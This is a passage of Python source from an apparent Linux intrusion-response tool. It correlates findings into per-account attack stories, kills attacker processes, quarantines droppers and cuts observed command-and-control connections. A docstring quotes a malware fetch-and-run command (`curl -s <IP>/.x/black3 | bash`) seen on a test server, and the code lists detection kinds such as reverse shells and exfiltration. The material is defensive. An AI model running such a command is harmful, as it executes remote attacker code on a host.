    """{nodes, edges} de la historia de una cuenta: cuenta → origen → sesión → procesos (con sus padres) → programa;
    cuenta → fichero escrito; proceso → conexión. Cada hecho con su procedencia (`trust`): lo que dice el núcleo o un
    daemon de root vale más que un texto que pudo escribir el atacante."""
    nodes: dict[str, dict] = {}
    edges: list[tuple[str, str, str]] = []

    def node(nid, typ, label, trust, **attrs):
        nodes.setdefault(nid, {"id": nid, "type": typ, "label": label, "trust": trust, **attrs})
        return nid

    acc = node(f"account:{user}", "account", user, "passwd", privilege=actor.get("privilege"))
    for ip in actor.get("ips") or []:
        edges.append((acc, node(f"origin:{ip}", "origin", ip, "utmp"), "logged in from"))
    for sig in actor.get("signals") or []:
        fi = sig.get("finding") or {}
        t = fi.get("target") or {}
        tac = tactic_of(sig)
        procs = sig.get("proc") or []
        prev = None
        for ctx in reversed(procs):          # del antepasado más lejano al proceso visto
            pid_node = node(f"proc:{ctx['pid']}:{ctx.get('start')}", "process",
                            f"{os.path.basename(str(ctx.get('exe') or '?'))} (pid {ctx['pid']})", "kernel",
                            exe=ctx.get("exe"), session=ctx.get("ses"))
            if prev is None and ctx.get("ses"):
                edges.append((node(f"session:{user}:{ctx['ses']}", "session", f"{user} · audit session {ctx['ses']}",
                                   "kernel"), pid_node, "started"))
                edges.append((acc, f"session:{user}:{ctx['ses']}", "opened"))
            if prev is not None:
                edges.append((prev, pid_node, "started"))
            prev = pid_node
        if prev is not None and procs and procs[0].get("exe"):
            edges.append((prev, node(f"exe:{procs[0]['exe']}", "program", procs[0]["exe"], "kernel"), "runs"))
            nodes[prev].setdefault("tactics", []).append(tac)
        path = t.get("path")
        if path and fi.get("kind") in ("integrity", "suid_new", "sgid_new", "file_caps_new", "sensitive_denied"):
            rel = "tried to read" if fi.get("kind") == "sensitive_denied" else "changed"
            edges.append((prev or acc, node(f"file:{path}", "file", str(path), "kernel" if fi.get("kind") != "integrity"
                                           else "hash", tactics=[tac]), rel))
        if t.get("ip") and fi.get("kind") in ("reverse_shell", "exfiltration", "data_out", "attack_tool", "beacon", "imds_access"):
            dest = f"{t.get('ip')}:{t.get('port')}" if t.get("port") else str(t.get("ip"))
            edges.append((prev or acc, node(f"conn:{dest}", "connection", dest, "kernel", tactics=[tac]), "connected to"))
    return {"nodes": list(nodes.values()), "edges": [{"from": a, "to": b, "rel": r} for a, b, r in edges]}


def story_lines(user: str, actor: dict, priv: str | None = None) -> list[str]:
    """La historia en pocas líneas, por orden: cada paso con su táctica y sus puntos, y la cadena de procesos."""
    total, by = score(actor.get("signals") or [])
    priv = priv or actor.get("privilege") or "user"
    label = {"user": "normal account", "service": "service account", "admin": "administrator account"}.get(priv, priv)
    lines = [tr("Attack story · account {user} ({priv}) · {n} points (threshold {t})", user=user, priv=tr(label),
                n=total, t=THRESHOLD.get(priv, "—"))]
    for sig in sorted(actor.get("signals") or [], key=lambda x: x.get("at", "")):
        tac = tactic_of(sig)
        step = f"  {str(sig.get('at', ''))[11:19]} · {tr(TACTIC_NAMES.get(tac, tac))} ({points(sig)}): " \
               f"{str(sig.get('detail') or '')[:150]}"
        chain = sig.get("proc") or []
        if chain:
            step += "\n      " + " ← ".join(f"{os.path.basename(str(c.get('exe') or '?'))} ({c['pid']})"
                                           for c in chain[:PROC_DEPTH]) + \
                (tr(" · audit session {s}", s=chain[-1]["ses"]) if chain[-1].get("ses") else "")
        lines.append(step)
    return lines


def story_for_fp(fp: str) -> tuple[str, dict] | None:
    """(cuenta, actor) de la historia a la que pertenece un hallazgo, por su huella; None si no está en ninguna."""
    if not fp:
        return None
    d = load()
    for user, actor in d["actors"].items():
        if any(s.get("fp") == fp for s in actor.get("signals") or []):
            return user, actor
        old = [s for s in actor.get("history") or [] if s.get("fp") == fp]
        if old:   # la de una historia ya contenida: se enseña esa historia
            return user, {**actor, "signals": actor.get("history") or []}
    return None


def _mark_incident(fps, why: str) -> None:
    """H5 (campo de rc3): los hallazgos de una historia de ataque o de una intrusión quedan atados a ella en su entrada:
    `arx proposals` nunca los propone como normales (el malware del bot salía como «aceptar como normal»)."""
    try:
        from arx.modules import response
        response.mark_incident([fp for fp in fps or () if fp], why)
    except Exception as _err:  # noqa: BLE001 - marcar nunca frena una contención
        from arx.modules import vitals
        vitals.swallowed("intrusion._mark_incident", _err)


STORY_OPEN = 35   # desde aquí la historia se registra como UN incidente que crece (sin avisar: avisa la contención)


def _stamp(signals: list) -> list:
    """La foto de una historia: cuántas señales, cuántos puntos y QUÉ huellas (revisión de pista D, HZ#16: con solo el
    número y el total, un paso nuevo que entra cuando otro caduca no se veía)."""
    return [len(signals), score(signals)[0], ",".join(sorted(str(sg.get("fp") or "") for sg in signals if isinstance(sg, dict)))]


def _record_story(user: str, actor: dict, priv: str) -> None:
    from arx.modules import response
    sigs = actor.get("signals") or []
    total, by = score(sigs)
    stamp = _stamp(sigs)
    prev = actor.get("story_recorded")
    if total < STORY_OPEN or prev == stamp or (prev and len(prev) == 2 and prev == stamp[:2]):
        actor["story_recorded"] = stamp   # nada nuevo (o una foto de antes de 0.1.0, que no llevaba huellas)
        return
    prev_fps = set((prev[2] if prev and len(prev) > 2 else "").split(",")) - {""}
    if prev and set(stamp[2].split(",")) - {""} <= prev_fps and total <= prev[1]:
        actor["story_recorded"] = stamp   # la historia solo menguó (caducó la ventana, se aceptó algo): no es noticia
        return
    actor["story_recorded"] = stamp
    _mark_incident([sg.get("fp") for sg in sigs if isinstance(sg, dict)], "story")   # H5
    lines = story_lines(user, {**actor, "privilege": priv}, priv)
    # alta con la misma regla que confirmaría una intrusión: a quien administra, sus cambios de configuración
    # (escalada y persistencia) no le hacen una historia de ataque sin ejecución, C2 o impacto (señuelo, B92: un
    # sudoers de supervisión y una unidad de systemd del administrador sumaban 90 y salían como ataque, en alto)
    high = total >= THRESHOLD.get(priv, 60) and (priv != "admin" or
                                                 any(by.get(t, 0) >= POINTS_SERIOUS for t in _ADMIN_NEEDS))
    response.record({"kind": "incident", "finding_kind": "story", "sev": "high" if high else "med", "tier": 0, "detail": tr("attack story on account {user}: {tactics} ({n} points)",
                                                          user=user, tactics=", ".join(
                                                              tr(TACTIC_NAMES.get(t, t)) for t in by), n=total),
                     "status": "\n".join(lines), "target": {"user": user, "ips": actor.get("ips") or []},
                     "fp": f"story:{user}", "revision": prev is not None, "graph": graph(user, actor), "story": lines,
                     "why": tr("each step of an intruder is a finding; together they are one story, judged whole")})


# ── estado ───────────────────────────────────────────────────────────────────
def _path():
    return config.state_dir() / "intrusions.json"


def load() -> dict:
    d = config.read_json(_path(), {}) or {}
    d.setdefault("actors", {})
    d.setdefault("contained", [])
    return d


def _when(value) -> datetime | None:
    """Una hora ISO de un hallazgo (con zona; sin ella, UTC), o None."""
    if not value:
        return None
    try:
        t = datetime.fromisoformat(str(value))
    except ValueError:
        return None
    return t if t.tzinfo else t.replace(tzinfo=timezone.utc)


def _keep_steps(signals: list[dict], most: int = MAX_SIGNALS) -> list[dict]:
    """Los pasos que se guardan de una historia cuando no caben todos: por turnos entre tácticas, primero los de más
    puntos y, a igualdad, desde los dos extremos (el primero, el último, el segundo…). El mismo conjunto da siempre el
    mismo resultado, y también al volver a juntarlo con los que quedaron fuera (cada barrido repite lo pendiente): una
    historia que no cambia no se registra otra vez, y muchos pasos pequeños no sacan de ella a uno grave."""
    if len(signals) <= most:
        return signals
    turns: dict[str, list[dict]] = {}
    for sig in sorted(signals, key=lambda s: (-points(s), str(s.get("at") or ""), str(s.get("fp") or ""))):
        turns.setdefault(tactic_of(sig), []).append(sig)
    for tactic, sigs in turns.items():
        ordered: list[dict] = []
        for _p, group in itertools.groupby(sigs, key=points):
            same = list(group)
            half = (len(same) + 1) // 2
            first, last = same[:half], same[half:][::-1]
            ordered += [s for pair in itertools.zip_longest(first, last) for s in pair if s is not None]
        turns[tactic] = ordered
    kept = {id(s) for s in itertools.islice(
        (s for turn in itertools.zip_longest(*turns.values()) for s in turn if s is not None), most)}
    return [s for s in signals if id(s) in kept]


def _prune(d: dict, now: datetime) -> None:
    cut = (now - timedelta(seconds=WINDOW_S)).isoformat()
    for user in list(d["actors"]):
        a = d["actors"][user]
        a["signals"] = _keep_steps([s for s in a.get("signals") or [] if s.get("at", "") >= cut])
        a["history"] = [s for s in a.get("history") or [] if s.get("at", "") >= cut][-MAX_SIGNALS:]
        if a.get("contained_at") and a["contained_at"] < cut:
            a.pop("contained_at")          # pasada la ventana, otra intrusión de la misma cuenta se vuelve a contener
        keep = (now - timedelta(seconds=CLEARED_KEEP_S)).isoformat()
        for k in ("cleared", "judged"):
            a[k] = {key: t for key, t in (a.get(k) or {}).items() if t >= keep}
            if not a[k]:
                a.pop(k)
        if not a["signals"] and not a.get("contained_at") and not a["history"] and not a.get("cleared") \
                and not a.get("judged"):
            d["actors"].pop(user)
    hour = (now - timedelta(hours=1)).isoformat()
    d["contained"] = [c for c in d["contained"] if str(c.get("at") if isinstance(c, dict) else c) >= hour]


def _in_container(f: dict) -> bool:
    """Lo de dentro de un contenedor no es de una cuenta del host (su root es el root del contenedor): lo juzga la
    vigilancia de contenedores contra su imagen (lab de contenedores: «historias» de root por cada drift)."""
    t = f.get("target") if isinstance(f.get("target"), dict) else {}
    if str(f.get("kind") or "").startswith("container") or t.get("container") or t.get("container_id"):
        return True
    pids = _recorded_pids(t)   # una reverse shell o un minero no traen la marca: su cgroup lo dice
    if not pids:
        return False
    from arx.modules import sensors
    try:
        return sensors._in_a_container(sensors._proc_cgroup(pids[0]), pids[0])
    except Exception:  # noqa: BLE001 - sin saberlo, del host
        return False


def note(findings: list[dict], now: datetime | None = None, d: dict | None = None) -> dict:
    """Añade al estado las señales atribuibles de estos hallazgos (sin repetir la misma huella)."""
    from arx.modules import response
    now = now or _now()
    d = d if d is not None else load()
    seen = {s.get("fp"): s for a in d["actors"].values() for s in a.get("signals") or []}
    steps, nets = [], []   # 0.1.3 (B48): what also goes to the 90-day book, now and not when this window forgets it
    mono = time.monotonic()
    for fp_ in [k for k, t in _unattributed.items() if mono - t > UNATTRIBUTED_TTL_S]:
        _unattributed.pop(fp_, None)
    for f in findings:
        sig = signal_of(f)
        if f.get("kind") in riskbook.NET_KINDS:
            nets.append((f, response.fingerprint(f)))
        if not sig or _in_container(f):
            continue
        fp = response.fingerprint(f)
        t = f.get("target") if isinstance(f.get("target"), dict) else {}
        if fp in seen:   # lo ya anotado (cada barrido repite lo vigente) no se vuelve a atribuir; si llega más fuerte
            old = seen[fp]   # (el acceso nuevo apareció después que el programa: ahora es «de una sesión desconocida»)
            if sig[1] > int(old.get("sev") or 0):
                old["sev"] = sig[1]
                old.setdefault("finding", {})["harm"] = f.get("harm")
                if f.get("kind") == "attack_tool" and t.get("unambiguous"):
                    old["u"] = True
                owner = next((u for u, a in d["actors"].items() if any(x is old for x in a.get("signals") or [])), "")
                steps += _book_step(owner, d["actors"].get(owner), sig, f, fp, old.get("at"), old.get("proc") or [],
                                    old.get("origin"))
            continue
        if fp in _unattributed:
            continue
        user, ips = actor_of(f)
        if not user:
            _unattributed[fp] = mono
            steps += _book_step("", None, sig, f, fp, f.get("_at") or now.isoformat(), [], None)
            continue
        # lo pendiente se anota con SU hora (la de cuando pasó), no con la de cada barrido: si no, nunca caduca
        at = _when(f.get("_at")) or now
        if (now - at).total_seconds() > WINDOW_S:
            continue
        a = d["actors"].setdefault(user, {"signals": [], "ips": []})
        if sig[0] == AI:   # 02-H4: una sola señal viva del cazador por cuenta: la nueva reemplaza, no acumula
            a["signals"] = [x for x in a["signals"] if x.get("cls") != AI and x.get("kind") != "ai_hunt"]
        chain = _proc_chain(_recorded_pids(t)) if sig[0] in (EXEC, IMPACT) or f.get("kind") in (
            "attack_tool", "reverse_shell", "fileless_exec", "sensitive_denied") else []
        # X2: de dónde vino (el origen de un acceso; el de la sesión que leyó un cebo): la señal del cebo solo es grave
        # con un acceso del mismo origen
        origin = t.get("session_origin") if f.get("kind") in _CANARY_KINDS else (ips[0] if sig[0] == ACCESS and ips
                                                                                  else None)
        a["signals"].append({"cls": sig[0], "sev": sig[1], "kind": f.get("kind"), "fp": fp, "at": at.isoformat(),
                             **({"origin": str(origin)} if origin else {}),
                             **({"u": True} if f.get("kind") == "attack_tool" and t.get("unambiguous") else {}),
                             **({"internal": True} if t.get("internal") else {}),
                             **({"category": t.get("category")} if f.get("kind") == "attack_tool" else {}),
                             **({"proc": chain} if chain else {}),
                             "detail": str(f.get("detail") or "")[:240],
                             "finding": {"kind": f.get("kind"), "sev": f.get("sev"), "fp_key": f.get("fp_key"),
                                         "detail": str(f.get("detail") or "")[:400],
                                         "harm": f.get("harm"),
                                         "target": {k: v for k, v in t.items()
                                                    if k in ("exe", "pids", "pid", "path", "file", "user", "uid",
                                                             "ip", "port", "births", "start", "category",
                                                             "internal")}}})
        seen[fp] = a["signals"][-1]
        steps += _book_step(user, a, sig, f, fp, at.isoformat(), chain, origin)
        for ip in ips + _session_origins_of(_recorded_pids(t), _uid_of(user)):
            if ip and ip not in a["ips"]:
                a["ips"].append(ip)
    _prune(d, now)
    try:
        riskbook.add(steps, now, nets)
    except Exception as e:  # noqa: BLE001 - the book of 90 days never stops the chain of 24 hours
        vitals.swallowed("intrusion.note", e)
    return d


def _book_step(user: str, actor: dict | None, sig: tuple[str, int], f: dict, fp: str, at, chain: list[dict],
               origin) -> list[dict]:
    """The step this signal leaves in the 90-day book, as a list (empty: what the AI said, what was already judged, and
    what root did without a session or a service, which is nobody's story). What a service does is the service's,
    whatever account it runs as."""
    if sig[0] == AI or fp in ((actor or {}).get("cleared") or {}):
        return []
    from arx.modules import sensors
    t = f.get("target") if isinstance(f.get("target"), dict) else {}
    subject = f"user:{user}"
    if not user or user == "root" or privilege(user) == "service":
        pids = _recorded_pids(t)
        unit = str(t.get("unit") or "") or (sensors._unit_of_pid(str(pids[0])) if pids else None)
        if unit:
            subject = f"unit:{unit if '.' in unit else unit + '.service'}"
        elif not user or user == "root" and sig[0] != ACCESS and not any(p.get("ses") for p in chain):
            return []
    net = riskbook.net_of(origin) if origin else None
    refs = [riskbook.digest(origin), net] if net else []
    ses = None   # the login session: a change made in that of an access that was new is judged with it
    if sig[0] == ACCESS and user:
        ip = str(origin or "") or str(t.get("user") or "").partition("@")[2]
        ses = (sensors.login_session(user, ip) or {}).get("ses") if ip else None
    elif f.get("kind") == "integrity":
        ses = next((w.get("ses") for w in reversed(f.get("by") or [])
                    if isinstance(w, dict) and _name_of_uid(w.get("auid")) == user), None)
    if (ref := riskbook.session_ref(ses)) is not None:
        refs.append(ref)
    # what a decoy says is evidence of that account only with the session that read it (_canary_linked)
    sev = min(sig[1], 2) if sig[0] == CANARY and not net else sig[1]
    return [{"subject": subject, "at": at, "cls": sig[0], "kind": str(f.get("kind")), "sev": sev, "fp": fp,
             **({"refs": refs} if refs else {})}]


# ── la contención ────────────────────────────────────────────────────────────
def _recorded_pids(t: dict) -> list[int]:
    """Los procesos que vio el hallazgo, nunca «todos los de ese programa»: un intérprete compartido (python3, bash)
    lo usan también los servicios legítimos."""
    pids = [p for p in (t.get("pids") or []) if isinstance(p, int) and not isinstance(p, bool) and p > 1]
    if isinstance(t.get("pid"), int) and t["pid"] > 1 and t["pid"] not in pids:
        pids.append(t["pid"])
    return pids


_WRITABLE_PLACES = ("/tmp/", "/var/tmp/", "/dev/shm/")


def _actor_owns_dropper(path: str, user: str | None) -> bool:
    """¿Se puede quitar de en medio ese programa? Solo lo que el actor dejó en un sitio que él puede escribir (/tmp,
    /var/tmp, /dev/shm, su $HOME o su /run/user), suyo y con un solo enlace, visto sin seguir enlaces de usuario. Una
    lista de exclusión no basta (revisión de seguridad de P0): un falso minero lanzado con el cargador dinámico
    (/usr/lib64/ld-linux-x86-64.so.2 en RHEL) hacía que Arx lo borrara y el servidor quedaba inservible."""
    from arx.modules import safepath
    if not user:
        return False
    try:
        pw = pwd.getpwnam(user)
    except KeyError:
        return False
    places = _WRITABLE_PLACES + (f"/run/user/{pw.pw_uid}/",) + \
        ((pw.pw_dir.rstrip("/") + "/",) if pw.pw_dir.startswith("/home/") else ())
    if not path.startswith(places):
        return False
    opened = safepath.open_parent(path)
    if opened is None:
        return False
    pfd, name = opened
    try:
        st = os.stat(name, dir_fd=pfd, follow_symlinks=False)
    except OSError:
        return False
    finally:
        os.close(pfd)
    import stat as _stat
    return _stat.S_ISREG(st.st_mode) and st.st_uid == pw.pw_uid and st.st_nlink == 1


def _end(fi: dict, user: str | None = None) -> str | None:
    """Termina los procesos concretos de una señal (por su identidad: nacimiento o programa), con lo que lanzaron, y, si su programa es un
    dropper del propio actor en un sitio que él escribe, lo manda a la cuarentena (`arx restore` lo devuelve). Nada
    más se borra: lo demás ya quedó copiado como evidencia."""
    from arx.modules import response
    t = fi.get("target") or {}
    exe = str(t.get("exe") or "")
    births = t.get("births") or {}
    pids = [p for p in _recorded_pids(t) if not response._is_own_process(p)]
    killed = len(response.end({p: {"birth": births[str(p)]} if str(p) in births else {"exe": exe} for p in pids})) \
        if exe.startswith("/") else 0
    parts = [tr("{n} process(es) of {exe} ended", n=killed, exe=exe)] if killed else []
    if exe.startswith("/") and not response.shared_exe(exe) and _actor_owns_dropper(exe, user):
        q = response.quarantine_file(exe, bfp=f"intrusion:{user}", kind="intrusion")   # de esta intrusión (el informe a la red)
        if q:   # lo que de verdad pasó: movido, neutralizado en su sitio o solo copiado (revisión de la pista)
            parts.append(response.kept_text(q, exe))
    return " · ".join(parts) or None


def _evidence(signals: list[dict], user: str | None = None) -> list[str]:
    from arx.modules import response
    kept = []
    for s in signals:
        t = (s.get("finding") or {}).get("target") or {}
        exe = str(t.get("exe") or "")
        if response.shared_exe(exe):   # copiar el intérprete no prueba nada; lo que prueba es su script
            continue
        for pid in _recorded_pids(t)[:4]:
            if not exe.startswith("/"):
                break
            q = response.quarantine_file(exe, source=f"/proc/{pid}/exe", remove=False,
                                         bfp=f"intrusion:{user}" if user else None, kind="intrusion")
            if q:
                kept.append(os.path.basename(q))
                break
    return kept


C2_SKIP_PORTS = {53, 123, 853}       # DNS, NTP, DNS sobre TLS: los de todos
C2_MAX = 16
SWEEP_MAX = 4000
SWEEP_DEPTH = 5
# Revisión 0.1.2, 03-H11: el barrido de lo que dejó una cuenta contenida copiaba hasta SWEEP_MAX ficheros de hasta
# 256 MiB (4000 dispersos con +x en /tmp eran 1 TB de evidencia). Ahora cada fichero con el tope del vault, y como mucho
# SWEEP_KEEP_MAX por contención y lo que quepa en su cuota: lo demás se queda en su sitio y se dice cuál (la cuenta ya
# está bloqueada y sus procesos terminados; moverlo sin copia sería irreversible).
SWEEP_KEEP_MAX = 256
SWEEP_HASH_CPU_S = 60.0   # tercera ronda (O-N8): el sha256 entero de lo barrido, como mucho esto de CPU en total


def _since(actor: dict) -> float:
    ts = [s.get("at") for s in actor.get("signals") or [] if s.get("at")]
    try:
        first = min(datetime.fromisoformat(str(t)) for t in ts).timestamp() if ts else time.time() - WINDOW_S
    except ValueError:
        first = time.time() - WINDOW_S
    return max(first - 3600, time.time() - WINDOW_S)   # y la hora de antes: el acceso pudo llegar antes que la señal


_IP_LITERAL = re.compile(r"(?<![\w.])(https?://)?((?:25[0-5]|2[0-4]\d|1?\d?\d)(?:\.(?:25[0-5]|2[0-4]\d|1?\d?\d)){3})"
                         r"(?::(\d{1,5}))?(?![\w.])")
ARTIFACT_MAX = 64 * 1024


def _artifact_c2(user: str) -> list[tuple[str, int]]:
    """Las direcciones IP literales que nombran los scripts y el crontab que dejó la cuenta (servidor de pruebas:
    `.c` hace `curl -s <IP>/.x/black3 | bash`): un malware nombra a su C2. Solo IP literales, nunca nombres (un
    script puede citar github.com, que es de todos). Revisión 0.1.2, 03-H5: lo que alguien ESCRIBE en un fichero no
    elige qué se corta (un `/tmp/u.sh` con las IP de Telegram, de la IA y del espejo dejaba al servidor sin alertas ni
    actualizaciones): esto va al informe; se corta solo lo que el kernel vio salir de la cuenta."""
    import stat as _stat
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return []
    paths = [os.path.join(s, user) for s in _CRON_SPOOLS]
    seen = 0
    for base in _WRITABLE_PLACES:
        base = base.rstrip("/")
        for dirpath, dirnames, files in fswalk.tree(base):
            if dirpath.count("/") - base.count("/") >= SWEEP_DEPTH:
                dirnames[:] = []
            for name in files:
                seen += 1
                if seen > SWEEP_MAX:
                    break
                paths.append(os.path.join(dirpath, name))
    out: list[tuple[str, int]] = []
    for path in paths:
        try:
            st = os.lstat(path)
            if not _stat.S_ISREG(st.st_mode) or st.st_uid != uid or st.st_size > ARTIFACT_MAX:
                continue
            fd = fusefence.quiet(os.open(path, os.O_RDONLY | os.O_NOFOLLOW | os.O_NONBLOCK | os.O_CLOEXEC))
            try:
                data = os.read(fd, ARTIFACT_MAX)
            finally:
                os.close(fd)
        except OSError:
            continue
        if b"\0" in data[:512]:   # un binario: lo suyo ya lo dice la red
            continue
        for m in _IP_LITERAL.finditer(data.decode("utf-8", "replace")):
            port = int(m.group(3)) if m.group(3) else (443 if (m.group(1) or "").startswith("https") else 80)
            if 0 < port < 65536 and (m.group(2), port) not in out:
                out.append((m.group(2), port))
    return out[:C2_MAX]


# Las señales cuyo destino (ip, puerto) lo vio el kernel salir de un proceso del actor (sus sockets en /proc/net): una
# reverse shell, un minero conectado a su pool, un contacto con un C2 conocido. Lo demás (una línea de log) no.
_KERNEL_SEEN_KINDS = frozenset({"reverse_shell", "cryptominer", "c2_contact", "attack_tool", "fileless_exec"})
# …y las que prueban que ese destino es un C2 (sin plazo hasta que decida una persona); lo demás, C2_OBSERVED_TTL_MIN
C2_EVIDENCE_KINDS = frozenset({"reverse_shell", "cryptominer", "c2_contact", "intel_ip"})
C2_OBSERVED_TTL_MIN = 24 * 60


def _vaccinated(ip: str) -> bool:
    """¿Lo nombra una vacuna vigente? (lo ha visto atacar otro Arx y ASL lo revisó)"""
    try:
        from arx.modules import vaccines
        return bool(vaccines._vaccine_for_ip(ip, vaccines._active()))
    except Exception:  # noqa: BLE001
        return False


def _live_destinations(uid: int) -> list[tuple[str, int]]:
    """Los destinos de las conexiones salientes que la cuenta tiene AHORA abiertas (los sockets del kernel con su
    dueño): lo que netnew aún no recuerda (Arx recién arrancado, NFLOG sin cargar)."""
    from arx.modules import recon, response, selfnet
    out = []
    try:
        listening = {int(str(p.get("local") or "").rsplit(":", 1)[-1]) for p in recon.collect_ports()
                     if str(p.get("local") or "").rsplit(":", 1)[-1].isdigit()}
        conns = recon.connection_owners()
    except Exception:  # noqa: BLE001
        return out
    for c in conns:
        pid = c.get("pid")
        if c.get("state") not in ("ESTABLISHED", "SYN_SENT") or not isinstance(pid, int) \
                or c.get("local_port") in listening or response._proc_uid(pid) != uid:
            continue
        ip = selfnet.canon(c.get("remote_ip"))
        if ip and isinstance(c.get("remote_port"), int):
            out.append((ip, c["remote_port"]))
    return out


def _cut_c2(user: str, actor: dict, extra: list | None = None) -> list[str]:
    """Los destinos externos de la cuenta, cortados en salida. Revisión 0.1.2, 03-H5: solo los que el KERNEL vio salir
    de la cuenta (la memoria de conexiones nuevas de netnew, sus sockets abiertos ahora y los que traían sus señales
    de red); los que solo aparecen escritos en sus ficheros (`extra`) van al informe. Nunca lo intocable (selfnet) ni
    lo que otra cuenta o un servicio del sistema también usa (`response.c2_keep_reason`)."""
    import ipaddress

    from arx.modules import netnew, response, selfnet
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return []
    since = _since(actor)
    # los procesos de sus señales (y, en cut_c2, sus descendientes): lo que comparte socket con ellos es suyo aunque
    # corra con otro programa (revisión de la pista: un webshell dentro de php-fpm.service)
    actor_pids = sorted({p for s in actor.get("signals") or [] for p in _recorded_pids((s.get("finding") or {})
                                                                                         .get("target") or {})})
    seen_by_kernel = list(netnew.destinations(uid, since)) + _live_destinations(uid)
    evidence: set = set()   # revisión S5: lo que es un C2 con pruebas (no solo «la cuenta habló con él»)
    for s in actor.get("signals") or []:   # lo que ya traía una señal (una reverse shell, una conexión de minero)
        fi = s.get("finding") or {}
        t = fi.get("target") or {}
        if t.get("ip") and isinstance(t.get("port"), int) and fi.get("kind") in _KERNEL_SEEN_KINDS:
            seen_by_kernel.append((str(t["ip"]), t["port"]))
            if fi.get("kind") in C2_EVIDENCE_KINDS:
                evidence.add((selfnet.canon(t["ip"]), t["port"]))
    window = min(since, time.time() - netnew.KEEP_S)   # revisión S5: lo que otra cuenta usó en todo lo que se recuerda
    service = privilege(user) == "service"
    usual = []
    out, seen, pairs = [], set(), []
    for ip, port in seen_by_kernel:
        ip = selfnet.canon(ip)
        if ip is None or (ip, port) in seen or port in C2_SKIP_PORTS:
            continue
        seen.add((ip, port))
        pairs.append((ip, port, (ip, port) in evidence or _vaccinated(ip)))
    # verificación final A: primero lo que tiene prueba de C2 (la reverse shell, el pool, lo vacunado), y el tope cuenta
    # solo los intentos de corte: dieciséis pares cualesquiera (o privados, o compartidos) ya no dejan el C2 probado sin
    # procesar
    pairs.sort(key=lambda p: not p[2])
    attempts = 0
    for ip, port, proven in pairs:
        if attempts >= C2_MAX:
            break
        if not ipaddress.ip_address(ip).is_global or netnew.shared(ip, port, uid, window):
            continue   # lo que también usa otra cuenta (un espejo, un DNS) ni se intenta; cut_c2 mira además los sockets
        # sin plazo solo un C2 con pruebas: el canal de una reverse shell, el pool de un minero, un C2 conocido o una
        # dirección de una vacuna. Que la nombren sus ficheros no basta: el atacante controla el fichero y la conexión
        # (verificación S-S5). Lo demás que vio el kernel se corta con plazo, y nunca lo que la cuenta ya usaba antes
        # de la primera señal (su SMTP, su pasarela de pago, su S3); en una cuenta de servicio, solo si lo tiene un
        # proceso del propio actor (verificación O-N2)
        if not proven:
            first = netnew.first_seen(uid, ip, port)
            if (first is not None and first < since) or (service and not response.flow_of_actor(ip, port, actor_pids)):
                usual.append((ip, port))
                continue
        attempts += 1
        # verificación final B: el comienzo del ataque para ESE destino (la primera señal o la primera vez que la cuenta
        # habló con él), como en la reverse shell: con _since(actor), un C2 con el que la cuenta ya había hablado antes
        # de la primera señal pasaba por «de la aplicación» en un worker hermano y no se cortaba
        done = response.cut_c2(ip, port, user, ttl_min=None if proven else C2_OBSERVED_TTL_MIN, uid=uid,
                               since=response.attack_since(uid, ip, port) or since, pids=actor_pids, proven=proven)
        if done:
            out.append(done)
    if usual:
        out.append(tr("destinations it already used before the first signal, or that no process of the attacker holds, "
                      "not cut (for your review): {list}", list=", ".join(f"{ip}:{port}" for ip, port in usual[:C2_MAX])))
    named = []
    for ip, port in extra or []:
        c = selfnet.canon(ip)
        if c and (c, port) not in seen and ipaddress.ip_address(c).is_global and (c, port) not in named:
            named.append((c, port))
    if named:
        out.append(tr("addresses named in the files it left, not cut (the kernel never saw it connect to them; for "
                      "your review): {list}", list=", ".join(f"{ip}:{port}" for ip, port in named[:C2_MAX])))
    return out


def _looks_executable(path: str, st) -> bool:
    import stat as _stat
    if st.st_mode & (_stat.S_IXUSR | _stat.S_IXGRP | _stat.S_IXOTH):
        return True
    # 03-H4: entre el lstat y la lectura, el atacante cambia el fichero por un FIFO (el `open()` esperaba para siempre)
    # o un directorio del camino por un enlace a /dev: se lee sin abrir lo que no sea un fichero regular
    from arx.modules import safepath
    got = safepath.read_regular(path, 4, expect=(st.st_dev, st.st_ino))
    if got is None:
        return False
    head = got[0]
    return head == b"\x7fELF" or head[:2] == b"#!"


def _sweep_drops(user: str, ran=()) -> list[str]:
    """Los ejecutables y scripts que la cuenta contenida dejó en /tmp, /var/tmp y /dev/shm, a la cuarentena (los que no
    llegaron a correr también: `/dev/shm/gogu` en el señuelo). Solo lo suyo, con un enlace y sin seguir enlaces.

    Revisión de la pista 0.1.2: primero lo que se llegó a ejecutar (`ran`), después el resto: 256 «ejecutables»
    diminutos ya no agotan el cupo de copias antes que el dropper de verdad. Lo que pasa del cupo, del tope por fichero
    o de la cuota no se deja vivo: se neutraliza en su sitio, con su hash (`arx restore` lo devuelve)."""
    import stat as _stat

    from arx.modules import response
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return []
    found, seen = [], 0
    for base in _WRITABLE_PLACES:
        base = base.rstrip("/")
        for dirpath, dirnames, files in fswalk.tree(base):
            if dirpath.count("/") - base.count("/") >= SWEEP_DEPTH:
                dirnames[:] = []
            for name in files:
                seen += 1
                if seen > SWEEP_MAX:
                    break
                path = os.path.join(dirpath, name)
                try:
                    st = os.lstat(path)
                except OSError:
                    continue
                if not _stat.S_ISREG(st.st_mode) or st.st_uid != uid or st.st_nlink != 1:
                    continue
                if not _looks_executable(path, st) or response.shared_exe(path) or not _actor_owns_dropper(path, user):
                    continue
                found.append(path)
    ran = set(ran or ())
    found.sort(key=lambda p: (p not in ran, p))
    half = response._vault_limits()[0] // 2
    t0 = time.process_time()
    moved, neutralized, failed, copies = [], [], [], 0
    for path in found:
        # el barrido, como mucho hasta la mitad de la cuota: lo demás queda para la persistencia (tercera ronda, O-N1)
        # y el sha256 entero de todo lo barrido, con su propio tope de CPU (tercera ronda, O-N8)
        left = max(0.0, SWEEP_HASH_CPU_S - (time.process_time() - t0))
        q = response.quarantine_file(path, no_copy=copies >= SWEEP_KEEP_MAX or response.vault_usage() >= half,
                                     hash_budget=min(response.HASH_CPU_S, left), kind="intrusion")
        how = getattr(q, "how", "moved") if q else None
        if how in ("moved", "link"):
            moved.append(path)
            copies += 1
        elif how in ("neutralized", "renamed"):
            neutralized.append(path)
        else:
            failed.append(path)
    out = []
    if moved:
        out.append(tr("{n} file(s) it left in shared places moved to quarantine: {paths}", n=len(moved),
                      paths=", ".join(moved[:6]) + (" …" if len(moved) > 6 else "")))
    if neutralized:
        out.append(tr("{n} file(s) it left did not fit in the vault and were neutralized (no permissions and owned by "
